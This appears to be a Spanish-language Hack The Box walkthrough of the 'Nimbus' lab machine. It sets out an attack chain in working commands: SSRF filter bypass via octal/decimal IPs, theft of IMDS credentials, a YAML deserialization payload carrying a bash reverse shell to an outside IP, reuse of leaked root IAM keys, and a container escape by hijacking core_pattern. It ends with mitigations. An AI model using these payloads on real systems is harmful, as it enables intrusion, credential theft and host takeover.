---
title: "HTB Walkthrough: Nimbus"
date: 2026-06-20
draft: false
description: "Walkthrough completo de la máquina Nimbus de Hack The Box. Dificultad Hard, Linux. SSRF con bypass de filtro textual (IP en octal/decimal) → robo de credenciales IAM temporales vía IMDS → acceso a cola SQS interna (LocalStack) → deserialización insegura de YAML en el worker (RCE como worker) → credenciales AWS de cuenta root filtradas en entorno del contenedor → escape de contenedor privilegiado de CodeBuild mediante secuestro de core_pattern."
tags: ["HackTheBox", "Linux", "Hard", "SSRF", "IMDS", "IAM", "AWS", "SQS", "YAML", "Deserialization", "RCE", "Docker", "ContainerEscape", "CorePattern", "LocalStack", "CodeBuild", "writeups"]
categories: ["HTB Walkthroughs"]
series: ["HackTheBox CPTS"]
---

{{< lead >}}
Walkthrough de **Nimbus** en Hack The Box. Máquina de dificultad **Hard** con **Linux**. El puerto 80 sirve un scheduler de tareas interno que expone un formulario de previsualización de jobs con dos vectores: un parámetro `url` con **filtro SSRF basado en comparación textual** (bypassable con IP en octal o decimal) y un parámetro `yaml_body` con un consumidor backend que usa **`yaml.load()` sin Loader seguro** (deserialización insegura). El bypass SSRF permite alcanzar el **IMDS de AWS** y robar credenciales temporales del rol `nimbus-web-role`, con las que se accede a una cola **SQS** interna emulada con **LocalStack**. Enviando un job YAML malicioso a esa cola se obtiene **RCE como `worker`**. El entorno del contenedor del worker filtra **credenciales de cuenta root IAM** de larga duración (`AKIA...`), que permiten crear un proyecto de **CodeBuild** con `privilegedMode: True`. El buildspec malicioso localiza el `upperdir` de overlayfs del contenedor, escribe un manejador de core dump ahí y **secuestra `/proc/sys/kernel/core_pattern`** (parámetro global del kernel, no aislado por namespaces) — una colisión de señal fuerza un core dump que el kernel del host ejecuta como root, copiando `root.txt` al `upperdir` compartido.
{{< /lead >}}

{{< badge >}}HackTheBox{{< /badge >}}
{{< badge >}}Linux{{< /badge >}}
{{< badge >}}Hard{{< /badge >}}

---

## 🗺️ Información de la Máquina

| Campo          | Detalle |
|----------------|---------|
| **Nombre**     | Nimbus |
| **SO**         | Linux |
| **Dificultad** | Hard |
| **IP**         | 10.129.19.163 |
| **vhost**      | nimbus.htb |
| **Técnicas**   | Bypass de filtro SSRF (octal/decimal) · IMDS IAM credential theft · SQS / LocalStack · YAML unsafe deserialization (RCE) · IAM root credentials en env · CodeBuild privilegedMode · core_pattern hijack (container escape) |

---

## 1. Reconocimiento

### 1.1 Escaneo de Puertos

```bash
nmap -p- --open -sS --min-rate 5000 -n -Pn 10.129.19.163
```

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

### 1.2 Detección de Servicios y Versiones

```bash
nmap -sC -sV -p80 nimbus.htb
```

```
PORT   STATE SERVICE VERSION
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Nimbus — Internal Job Scheduler
|_http-server-header: nginx/1.24.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

> **💡 Superficie de ataque:** dos servicios expuestos — SSH y HTTP. El único punto de entrada visible es una aplicación web, **Nimbus**, descrita como *"Internal Job Scheduler"*, sobre el vhost `nimbus.htb`.

---

## 2. Enumeración Web

La página principal es un panel interno de programación de tareas. Se mencionan dos detalles relevantes: **Marcus** tiene permisos para aprobar accesos SSH, y los jobs se definen en formato **YAML**.

### 2.1 Fuzzing de Subdominios

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  -u http://nimbus.htb/ -H "Host: FUZZ.nimbus.htb" -fs 178
```

```
aws   [Status: 403, Size: 305, Words: 28, Lines: 8, Duration: 51ms]
```

> **🔍 Hallazgo:** existe un vhost `aws.nimbus.htb`, responde con 403 — un endpoint interno no expuesto para acceso directo.

### 2.2 Healthcheck de la Aplicación

```
GET /api/v1/health
```

```json
{
  "queue":     "http://aws.nimbus.htb",
  "scheduler": "http://aws.nimbus.htb",
  "storage":   "http://aws.nimbus.htb"
}
```

> **🧠 Análisis:** los tres microservicios internos (`queue`, `scheduler`, `storage`) apuntan al mismo host. Es el patrón típico de **LocalStack**: un único endpoint que emula múltiples servicios de AWS (SQS, S3, CodeBuild…) en un solo proceso. Todo el backend de Nimbus depende de ese endpoint interno.

### 2.3 La Sección `/jobs` — Dos Vectores

**"By URL"** → `POST /jobs/preview` con parámetro `url`

La página avisa: *"Internal addresses and metadata endpoints are blocked."* — hay un filtro SSRF. Que lo mencionen explícitamente es una pista clásica de HTB: el filtro existe, pero probablemente sea superficial.

**"Paste YAML"** → `POST /jobs/preview` con parámetro `yaml_body`

La página avisa: *"Parsed with safe_load. No code execution at submission time."*

Este mensaje tiene doble lectura: `yaml.safe_load()` bloquea tags peligrosos como `!!python/object/apply:...` en la **previsualización** — pero la frase *"no code execution **at submission time**"* implica que el código **sí se ejecutará en otro momento**, cuando el job pase a ejecución real, procesado por un componente distinto (el *worker*) que no tiene por qué usar el mismo parser seguro.

---

## 3. Explotación SSRF — Bypass del Filtro

El filtro bloquea representaciones literales obvias (`169.254.169.254`, `aws.nimbus.htb`, `localhost`…). Se prueban representaciones alternativas de la IP de metadatos de AWS:

```bash
cat > ssrf_test.sh << 'EOF'
#!/bin/bash
PAYLOADS=(
  "http://0251.0376.0251.0376/?x.yaml"
  "http://2852039166/?x.yaml"
  "http://0xA9.0xFE.0xA9.0xFE/?x.yaml"
  "http://[::ffff:169.254.169.254]/?x.yaml"
)
for p in "${PAYLOADS[@]}"; do
  echo "=== Probando: $p ==="
  curl -s -X POST http://nimbus.htb/jobs/preview \
    --data-urlencode "url=$p" | grep -i -E "block|denied|Fetched|HTTP 200"
  echo ""
done
EOF
chmod +x ssrf_test.sh && ./ssrf_test.sh
```

```
=== Probando: http://0251.0376.0251.0376/?x.yaml ===
<div class="meta">Fetched: <code>http://0251.0376.0251.0376/?x.yaml</code> · HTTP 200</div>

=== Probando: http://2852039166/?x.yaml ===
<div class="meta">Fetched: <code>http://2852039166/?x.yaml</code> · HTTP 200</div>
```

> **✅ Bypass confirmado.** La **notación octal** (`0251.0376.0251.0376`) y la **notación decimal** (`2852039166`) de `169.254.169.254` no son reconocidas por el filtro de cadenas, pero sí son resueltas correctamente por el cliente HTTP subyacente. Es el bypass más clásico de los filtros SSRF que comparan strings en lugar de resolver y validar la dirección real de destino.

---

## 4. SSRF → Robo de Credenciales IAM (IMDS)

Con el bypass confirmado, se enumera el **Instance Metadata Service (IMDS)**:

```bash
# Enumerar el rol IAM de la instancia
curl -s -X POST http://nimbus.htb/jobs/preview \
  --data-urlencode "url=http://2852039166/latest/meta-data/iam/security-credentials/?x.yaml" \
  > /tmp/resp.html
grep -A 30 'class="panel"' /tmp/resp.html | sed 's/<[^>]*>//g' | grep -v '^\s*$'
```

```
nimbus-web-role
```

```bash
# Obtener las credenciales temporales del rol
curl -s -X POST http://nimbus.htb/jobs/preview \
  --data-urlencode "url=http://2852039166/latest/meta-data/iam/security-credentials/nimbus-web-role?x.yaml" \
  > /tmp/resp.html
grep -A 30 'class="panel"' /tmp/resp.html | sed 's/<[^>]*>//g' | grep -v '^\s*$'
```

```json
{
  "Code":            "Success",
  "LastUpdated":     "2026-06-20T21:03:08Z",
  "Type":            "AWS-HMAC",
  "AccessKeyId":     "ASIAQX4PG7L2K9M3N5R8",
  "SecretAccessKey": "bXJ7K8mP/q2Hf+vN9wT4LcRe5Y1Aoz3DhU6gKjQs",
  "Token":           "IQoJb3JpZ2luX2VjEHQaCXVz...(largo)",
  "Expiration":      "2026-06-21T03:03:08Z"
}
```

> **🔑 Credenciales STS obtenidas** para el rol `nimbus-web-role`. El prefijo `ASIA...` confirma que son temporales (emitidas por STS), no de larga duración.

---

## 5. Acceso a los Servicios Internos AWS (LocalStack)

```bash
export AWS_ACCESS_KEY_ID="ASIAQX4PG7L2K9M3N5R8"
export AWS_SECRET_ACCESS_KEY="bXJ7K8mP/q2Hf+vN9wT4LcRe5Y1Aoz3DhU6gKjQs"
export AWS_SESSION_TOKEN="IQoJb3JpZ2luX2VjEHQaCXVz..."
export AWS_DEFAULT_REGION="us-east-1"

aws --endpoint-url=http://aws.nimbus.htb sts get-caller-identity
```

```json
{
  "UserId":  "AROAQX4PG7L2K9M3N5R8H:i-0a1b2c3d4e5f6789a",
  "Account": "847219365028",
  "Arn":     "arn:aws:sts::847219365028:assumed-role/nimbus-web-role/i-0a1b2c3d4e5f6789a"
}
```

```bash
aws --endpoint-url=http://aws.nimbus.htb sqs list-queues
```

```json
{"QueueUrls": ["http://floci:4566/847219365028/nimbus-jobs"]}
```

> **🧠 Análisis:** la URL de la cola apunta a `floci:4566` — `floci` es el nombre de host interno del contenedor de **LocalStack**, escuchando en su puerto por defecto. El nombre de la cola, `nimbus-jobs`, es exactamente la cola que el scheduler utiliza para encolar los jobs que luego procesa el *worker*.

---

## 6. RCE — Deserialización Insegura de YAML en el *Worker*

La previsualización de la app usa `yaml.safe_load()`. Pero la pista *"no code execution at submission time"* sugería que el *worker* que consume la cola es un proceso separado con su propio parser. Se envía directamente un mensaje a `nimbus-jobs` con un tag YAML inseguro:

```bash
PAYLOAD='name: shell-test
schedule: "* * * * *"
runtime: !!python/object/apply:os.system
  - "bash -c \"bash -i >& /dev/tcp/10.10.14.211/8000 0>&1\""'

aws --endpoint-url=http://aws.nimbus.htb sqs send-message \
  --queue-url "http://floci:4566/847219365028/nimbus-jobs" \
  --message-body "$PAYLOAD"
```

```json
{
  "MD5OfMessageBody": "5a059680fd43d77e01a8e8d02219bcad",
  "MessageId":        "53d3907a-e7e1-4abc-80fb-f3561a545e11"
}
```

```bash
nc -lvnp 8000
```

```
Listening on 0.0.0.0 8000
Connection received on 10.129.19.163 55990
bash: cannot set terminal process group (1): Inappropriate ioctl for device
worker@3d9949002399:/app$
```

> **✅ RCE confirmada.** El *worker* deserializa el campo `runtime` con `yaml.load()` sin Loader seguro, ejecutando el `os.system(...)` incrustado en el tag `!!python/object/apply`. El "safe_load en la previsualización" nunca protegía el sistema — solo el formulario frontend.

### Shell Estable

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

---

## 7. User Flag

```bash
cat /home/worker/user.txt
```

> 🔑 User flag obtenida.

---

## 8. Post-Explotación — Credenciales AWS Root Filtradas en el Entorno

```bash
env | grep AWS
```

```
AWS_DEFAULT_REGION=us-east-1
AWS_ACCESS_KEY_ID=AKIA7P3R9X4K8M2L5VHN
AWS_SECRET_ACCESS_KEY=dM4nV/q8Hf7LcRpZ2eY1KjBxN5Aozs3T6gU9JfWh
AWS_ENDPOINT_URL=http://aws.nimbus.htb
QUEUE_URL=http://aws.nimbus.htb/847219365028/nimbus-jobs
```

> **🔍 Hallazgo crítico:** el contenedor del *worker* tiene un segundo par de credenciales AWS en su propio entorno. A diferencia de las anteriores (prefijo `ASIA...`, temporales), estas empiezan por **`AKIA...`** — prefijo de credenciales de **larga duración**, no ligadas a ningún rol asumido.

```bash
export AWS_ACCESS_KEY_ID="AKIA7P3R9X4K8M2L5VHN"
export AWS_SECRET_ACCESS_KEY="dM4nV/q8Hf7LcRpZ2eY1KjBxN5Aozs3T6gU9JfWh"
unset AWS_SESSION_TOKEN

aws --endpoint-url=http://172.18.0.2:4566 sts get-caller-identity
```

```json
{
  "UserId":  "847219365028",
  "Account": "847219365028",
  "Arn":     "arn:aws:iam::847219365028:root"
}
```

> **🏆 Credencial de impacto máximo:** `arn:...:root` — las credenciales de la **cuenta root de IAM** del entorno LocalStack. Control total sobre cualquier servicio AWS emulado, incluido **CodeBuild**, que puede ejecutar contenedores con `privilegedMode: True`.

---

## 9. Escalada de Privilegios — Escape de Contenedor vía CodeBuild + `core_pattern`

### 9.1 Por Qué CodeBuild

Con credenciales root IAM, se instancia un proyecto de CodeBuild:

```python
import boto3

FLOCI   = 'http://floci:4566'
PROJECT = 'nimbus-poc'

cb = boto3.client(
    'codebuild',
    region_name='us-east-1',
    endpoint_url=FLOCI,
    aws_access_key_id='test',       # LocalStack no valida credenciales
    aws_secret_access_key='test',
)
```

> **🧠 Detalle:** se usan credenciales dummy (`test`/`test`) — LocalStack no valida la autenticación de IAM. Es un fallo adicional independiente, que el exploit aprovecha.

El entorno se configura con `privilegedMode: True`:

```python
environment={
    'type':          'LINUX_CONTAINER',
    'computeType':   'BUILD_GENERAL1_SMALL',
    'image':         'floci/floci:latest',
    'privilegedMode': True,
}
```

`privilegedMode: True` equivale a `docker run --privileged`: el contenedor del build arranca con el conjunto completo de capabilities Linux (`CapEff=0x1ffffffffff`), sin el perfil seccomp/AppArmor restrictivo habitual.

### 9.2 El `buildspec` y la Técnica de Escape

```yaml
version: 0.2
phases:
  build:
    commands:
      # 1. Localizar el upperdir de overlayfs de este contenedor en el host
      - UDIR=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /proc/self/mountinfo | head -1)
      # 2. Escribir el script que se ejecutará como root del host
      - printf '#!/bin/sh\ncat /root/root.txt > %s/rootflag.txt\nchmod 777 %s/rootflag.txt\n' "$UDIR" "$UDIR" > /exploit_root.sh
      - chmod +x /exploit_root.sh
      # 3. Secuestrar el manejador global de core dumps del kernel
      - echo "|${UDIR}/exploit_root.sh" > /proc/sys/kernel/core_pattern
      # 4. Forzar un core dump para disparar el manejador
      - ulimit -c unlimited
      - bash -c 'kill -11 $$'
      - sleep 4
      # 5. Leer la flag que el manejador escribió en el upperdir
      - cat /rootflag.txt | base64 -w0
```

**Por qué funciona:**

1. **`/proc/sys/kernel/core_pattern`** es un parámetro **global del kernel**, no aislado por namespaces. Cuando empieza por `|`, el kernel interpreta el resto como un *manejador* al que canaliza el volcado de memoria de cualquier proceso que colapse — y lo ejecuta con privilegios de **root**, fuera del container runtime, en el contexto del kernel del host.

2. Con `privilegedMode: True` (sin namespace de usuario remapeado ni seccomp restrictivo), escribir en ese sysctl desde dentro del contenedor **sobrescribe el `core_pattern` real del host** que ejecuta todos los contenedores.

3. El **`upperdir`** de `/proc/self/mountinfo` es la capa de escritura de **overlayfs** de este contenedor tal como existe en el sistema de ficheros real del host. Cualquier fichero escrito ahí desde dentro del contenedor es un fichero del host — y viceversa.

4. Al enviar `SIGSEGV` (`kill -11 $$`), el kernel del **host** invoca el manejador (`exploit_root.sh`, ubicado en el `upperdir`) **como root del host**.

5. El script copia `/root/root.txt` al `upperdir`, que el build puede leer desde dentro del contenedor.

### 9.3 Orquestación Completa

El script `nimbusexploit.py` encadena toda la cadena de forma automatizada:

```
1. Listener HTTP local (/user, /root)
2. SSRF (IP octal) → IMDS → credenciales temporales nimbus-web-role
3. Payload YAML malicioso → SQS nimbus-jobs → RCE como worker → user.txt
4. Reutilización del mismo worker vulnerable: job YAML con código Python que
   crea el cliente boto3 de CodeBuild y lanza el build privilegiado
5. Build → core_pattern hijack → exploit_root.sh como root del host → root.txt
6. Callback HTTP → flags recibidas en el listener local
```

---

## 10. Root Flag

```
root.txt capturado vía callback HTTP desde el buildspec malicioso.
```

> 🏁 Root flag obtenida.

---

## 11. Resumen y Lecciones Aprendidas

**Cadena de compromiso:**

1. **Reconocimiento** → Nmap revela SSH y HTTP. `aws.nimbus.htb` descubierto por fuzzing de subdominios. El healthcheck confirma backend de tipo LocalStack.
2. **Bypass SSRF** → El filtro compara strings, no resuelve IPs. `169.254.169.254` en octal (`0251.0376.0251.0376`) o decimal (`2852039166`) bypasea el filtro.
3. **IMDS** → SSRF hacia el Instance Metadata Service → credenciales temporales STS del rol `nimbus-web-role` (`ASIA...`).
4. **SQS** → Las credenciales dan acceso a la cola interna `nimbus-jobs` en LocalStack.
5. **YAML RCE** → El worker consume la cola con `yaml.load()` sin Loader seguro → `!!python/object/apply:os.system` → shell como `worker`.
6. **User flag** → `/home/worker/user.txt`.
7. **IAM root creds** → Variable de entorno `AWS_ACCESS_KEY_ID=AKIA...` en el contenedor del worker → credenciales de cuenta root IAM de larga duración.
8. **CodeBuild** → Con credenciales root IAM, se crea un proyecto CodeBuild con `privilegedMode: True` en LocalStack.
9. **Container escape** → buildspec localiza `upperdir` de overlayfs, escribe manejador, secuestra `core_pattern` global del kernel, fuerza core dump → kernel del host ejecuta el manejador como root → copia `root.txt` al `upperdir`.
10. **Root flag** → capturada vía callback HTTP desde el buildspec.

**Qué aprendí de esta máquina:**

- **Los filtros SSRF basados en comparación de strings son siempre bypassables.** La dirección `169.254.169.254` tiene docenas de representaciones equivalentes (octal, decimal, hexadecimal, IPv6 mapeada, DNS rebinding…). El único filtro robusto es resolver la dirección, seguir todas las redirecciones y validar la IP final contra una lista de rangos prohibidos antes de permitir la petición.

- **IMDSv1 es inherentemente vulnerable a SSRF.** El endpoint de metadatos responde a cualquier GET sin ningún token adicional. Con IMDSv2 el SSRF necesita primero hacer un PUT para obtener un token (no reenviable por la mayoría de técnicas SSRF simples), lo que eleva significativamente la barra de explotación.

- **Un `yaml.safe_load()` en el frontend no protege al backend si el worker usa `yaml.load()`.** El parser seguro en la previsualización da una falsa sensación de seguridad. La consistencia del mecanismo de deserialización en todos los puntos del sistema que procesen datos externos es obligatoria — no es suficiente validar en la entrada si un consumidor posterior reprocesa el mismo dato sin restricciones.

- **Las credenciales de larga duración de AWS en variables de entorno de un contenedor de aplicación son un riesgo de seguridad máximo.** Especialmente si ese contenedor tiene alguna superficie de ataque (aquí, el YAML RCE). Las credenciales AKIA de cuenta root deberían no existir en absoluto para cargas de trabajo; los roles de servicio de mínimo privilegio con credenciales temporales rotadas son el mecanismo correcto.

- **`privilegedMode: True` en CodeBuild (o `--privileged` en Docker) equivale a acceso root al host.** Un contenedor privilegiado puede modificar sysctls globales del kernel como `core_pattern` que no están aislados por namespaces. El remapeo de user namespaces y los perfiles seccomp/AppArmor que bloqueen escrituras en `/proc/sys/kernel/` son las defensas correctas.

- **El mecanismo de `core_pattern` del kernel es una técnica de escape de contenedores privilegiados bien documentada.** Si un atacante puede escribir en `/proc/sys/kernel/core_pattern` desde dentro de un contenedor privilegiado, puede ejecutar código como root del host con solo provocar cualquier core dump en el sistema. No es una vulnerabilidad nueva — es una consecuencia conocida de no usar user namespaces remapeados en combinación con `privilegedMode`.

**Mitigaciones:**

| Vector | Mitigación |
|--------|------------|
| Filtro SSRF basado en comparación de strings | Resolver y validar la IP de destino (incluidas redirecciones) antes de permitir la petición; usar allowlist en vez de denylist |
| IMDSv1 accesible sin token | Forzar **IMDSv2** (PUT token obligatorio, no reenviable por SSRF GET simple); filtrar `169.254.169.254` a nivel de red |
| Rol IAM con permisos excesivos sobre SQS | Mínimo privilegio: el rol de la app web no debería poder encolar mensajes en colas internas de procesamiento |
| `yaml.load()` sin Loader seguro en el worker | Usar `yaml.safe_load()` o `yaml.load(data, Loader=yaml.SafeLoader)` en todos los puntos de deserialización, incluidos los consumidores de colas |
| Credenciales root IAM de larga duración en variables de entorno | Nunca usar la cuenta root para cargas de trabajo; usar roles de servicio de mínimo privilegio con credenciales temporales; nunca inyectar secretos de alto privilegio como env vars en contenedores con superficie de ataque |
| LocalStack sin validación de credenciales IAM | Si se usa un emulador de AWS conectado a datos sensibles, habilitar la validación de autenticación disponible y tratarlo como una cuenta AWS real |
| CodeBuild con `privilegedMode: True` sin restricciones adicionales | Deshabilitar `privilegedMode` salvo necesidad estrictamente justificada; usar user namespace remapping; aplicar perfiles seccomp/AppArmor que bloqueen escritura en sysctls del kernel |
| `/proc/sys/kernel/core_pattern` modificable desde contenedor privilegiado | User namespace remapping + `maskedPaths` sobre `/proc/sys/kernel/` en el runtime del contenedor |
